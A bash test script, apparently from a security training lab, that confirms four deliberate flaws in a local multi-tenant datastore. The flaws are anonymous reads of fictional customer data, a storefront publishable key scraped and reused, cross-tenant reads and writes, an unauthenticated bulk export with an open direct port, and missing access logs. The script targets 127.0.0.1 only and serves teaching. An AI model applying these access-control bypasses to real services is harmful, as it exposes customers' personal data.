#!/usr/bin/env bash
# main（脆弱な構成）で、教材の4つの不備が再現できることを確かめる。
# 1件でも期待と違えば終了コード 1 で止まる。ローカル（127.0.0.1）の自分のラボだけを対象にする。
set -euo pipefail

cd "$(dirname "$0")/.."
PORT="${LAB_PORT:-23520}"
DIRECT_PORT="${LAB_DIRECT_PORT:-23521}"
BASE_URL="http://127.0.0.1:${PORT}"
SERVICE_ID="jusnity-tenant-datastore-lab"

TMP_DIR="$(mktemp -d)"
trap 'rm -rf "$TMP_DIR"' EXIT

fail() {
  echo "FAIL: $*" >&2
  exit 1
}

# req <METHOD> <PATH> <KEY or -> <BODY or -> <OUTFILE>  → HTTP 状態コードを標準出力へ
req() {
  local method="$1" path="$2" key="$3" body="$4" out="$5"
  if [[ "$key" == "-" && "$body" == "-" ]]; then
    curl -sS -m 5 -o "$out" -w '%{http_code}' -X "$method" "${BASE_URL}${path}"
  elif [[ "$key" == "-" ]]; then
    curl -sS -m 5 -o "$out" -w '%{http_code}' -X "$method" -H 'Content-Type: application/json' --data "$body" "${BASE_URL}${path}"
  elif [[ "$body" == "-" ]]; then
    curl -sS -m 5 -o "$out" -w '%{http_code}' -X "$method" -H "Authorization: Bearer ${key}" "${BASE_URL}${path}"
  else
    curl -sS -m 5 -o "$out" -w '%{http_code}' -X "$method" -H "Authorization: Bearer ${key}" -H 'Content-Type: application/json' --data "$body" "${BASE_URL}${path}"
  fi
}

# json_has <FILE> <文字列...>：JSON として読めて、すべての文字列を含むか
json_has() {
  python3 - "$@" <<'PY'
import json, pathlib, sys
raw = pathlib.Path(sys.argv[1]).read_text(encoding="utf-8")
try:
    json.loads(raw)
except Exception:
    sys.exit(1)
sys.exit(0 if all(m in raw for m in sys.argv[2:]) else 1)
PY
}

echo "=== [0] Waiting for service readiness (${BASE_URL}/ready) ==="
ready_ok=0
for _ in $(seq 1 40); do
  resp="$(curl -fsS -m 2 "${BASE_URL}/ready" 2>/dev/null || true)"
  if echo "$resp" | python3 -c 'import sys,json; d=json.load(sys.stdin); sys.exit(0 if d.get("service")=="jusnity-tenant-datastore-lab" else 1)' 2>/dev/null; then
    ready_ok=1
    break
  fi
  sleep 1
done
if [[ "$ready_ok" -ne 1 ]]; then
  echo "ERROR: ${SERVICE_ID} did not become ready on ${BASE_URL} (another service on this port?)" >&2
  exit 1
fi

pre_logs="$(docker compose exec -T db psql -U postgres -d lab_datastore -t -A -c "SELECT count(*) FROM lab_access_log;")"
if ! [[ "$pre_logs" =~ ^[0-9]+$ ]]; then
  fail "could not read lab_access_log count (got '${pre_logs}')"
fi

echo "=== [1] Layer 1: personal-data collection readable without any key (initial template default = public) ==="
code="$(req GET /v1/t/shop-a/collections/orders/records - - "$TMP_DIR/a_orders.json")"
[[ "$code" == "200" ]] || fail "expected anonymous read of shop-a/orders to return 200, got ${code}"
json_has "$TMP_DIR/a_orders.json" "山田 太郎" "090-0000-0011" "taro.yamada@example.invalid" "会場受け取り" \
  || fail "anonymous read of shop-a/orders did not contain the fictional personal data"

probe="probe_$(python3 -c 'import secrets; print(secrets.token_hex(4))')"
marker="MARK-${probe}"
code="$(req POST /admin/tenants/shop-a/collections demo_ops_admin "{\"name\":\"${probe}\",\"contains_personal\":true}" "$TMP_DIR/prov.json")"
[[ "$code" == "201" ]] || fail "expected provisioning of ${probe} to return 201, got ${code}"
python3 - "$TMP_DIR/prov.json" <<'PY' || fail "new collection was not provisioned as public"
import json, pathlib, sys
d = json.loads(pathlib.Path(sys.argv[1]).read_text(encoding="utf-8"))
sys.exit(0 if d.get("read_acl") == "public" else 1)
PY
code="$(req POST "/v1/t/shop-a/collections/${probe}/records" demo_srv_shop_a "{\"name\":\"${marker}\"}" "$TMP_DIR/probe_create.json")"
[[ "$code" == "201" ]] || fail "expected server-key create on ${probe} to return 201, got ${code}"
code="$(req GET "/v1/t/shop-a/collections/${probe}/records" - - "$TMP_DIR/probe_read.json")"
[[ "$code" == "200" ]] || fail "expected anonymous read of new collection ${probe} to return 200, got ${code}"
json_has "$TMP_DIR/probe_read.json" "$marker" || fail "anonymous read of ${probe} did not return the probe record"
echo "REPRODUCED Layer 1: shop-a/orders (name/phone/email/reservation) and a newly provisioned personal collection are readable with no key."

echo "=== [2] Layer 2: publishable key (taken from the storefront page) and another tenant's key can read private data ==="
code="$(req GET /v1/t/shop-b/collections/orders/records - - "$TMP_DIR/b_anon.json")"
[[ "$code" == "401" ]] || fail "positive control: expected anonymous read of private shop-b/orders to return 401, got ${code}"

code="$(req GET /shop/shop-b/ - - "$TMP_DIR/shop_b.html")"
[[ "$code" == "200" ]] || fail "expected storefront page of shop-b to return 200, got ${code}"
pub_b="$(python3 - "$TMP_DIR/shop_b.html" <<'PY'
import pathlib, re, sys
m = re.search(r"data-publishable-key='([^']+)'", pathlib.Path(sys.argv[1]).read_text(encoding="utf-8"))
print(m.group(1) if m else "")
PY
)"
[[ -n "$pub_b" ]] || fail "publishable key not found in shop-b storefront page"

code="$(req GET /v1/t/shop-b/collections/orders/records "$pub_b" - "$TMP_DIR/b_pub.json")"
[[ "$code" == "200" ]] || fail "expected publishable-key read of shop-b/orders to return 200, got ${code}"
json_has "$TMP_DIR/b_pub.json" "佐藤 花子" "090-0000-0021" "hanako.sato@example.invalid" || fail "publishable-key read did not return shop-b personal data"

code="$(req GET /v1/t/shop-b/collections/orders/records demo_srv_shop_a - "$TMP_DIR/b_cross.json")"
[[ "$code" == "200" ]] || fail "expected shop-a server key to read shop-b/orders (missing tenant check), got ${code}"
json_has "$TMP_DIR/b_cross.json" "佐藤 花子" || fail "cross-tenant read did not return shop-b personal data"

code="$(req POST /v1/t/shop-b/collections/orders/records demo_pub_shop_a "{\"order_code\":\"X-${probe}\"}" "$TMP_DIR/b_cross_create.json")"
[[ "$code" == "201" ]] || fail "expected shop-a publishable key to write into shop-b/orders (missing tenant check), got ${code}"
echo "REPRODUCED Layer 2: storefront publishable key reads private orders, and shop-a keys cross into shop-b."

echo "=== [3] Layer 3: legacy bulk-export path and direct API port bypass the gateway ==="
code="$(req GET /v1/t/shop-b/export - - "$TMP_DIR/export_b.json")"
[[ "$code" == "200" ]] || fail "expected anonymous legacy export of shop-b to return 200, got ${code}"
json_has "$TMP_DIR/export_b.json" "佐藤 花子" "渡辺 健太" || fail "legacy export did not dump shop-b personal data"

direct_resp="$(curl -fsS -m 3 "http://127.0.0.1:${DIRECT_PORT}/ready" 2>/dev/null || true)"
if ! echo "$direct_resp" | python3 -c 'import sys,json; d=json.load(sys.stdin); sys.exit(0 if d.get("service")=="jusnity-tenant-datastore-lab" else 1)' 2>/dev/null; then
  fail "expected direct API port ${DIRECT_PORT} to serve ${SERVICE_ID}"
fi
echo "REPRODUCED Layer 3: /v1/t/shop-b/export dumps all collections without a key, and direct port ${DIRECT_PORT} is open."

echo "=== [4] Layer 4: none of the reads above were recorded ==="
post_logs="$(docker compose exec -T db psql -U postgres -d lab_datastore -t -A -c "SELECT count(*) FROM lab_access_log;")"
if [[ "$post_logs" != "$pre_logs" ]]; then
  fail "expected no new lab_access_log rows on vulnerable main (pre=${pre_logs}, post=${post_logs})"
fi
echo "REPRODUCED Layer 4: lab_access_log new rows = 0 (pre=${pre_logs}, post=${post_logs})."

echo "ALL VULNERABILITY REPRODUCTION CHECKS PASSED"
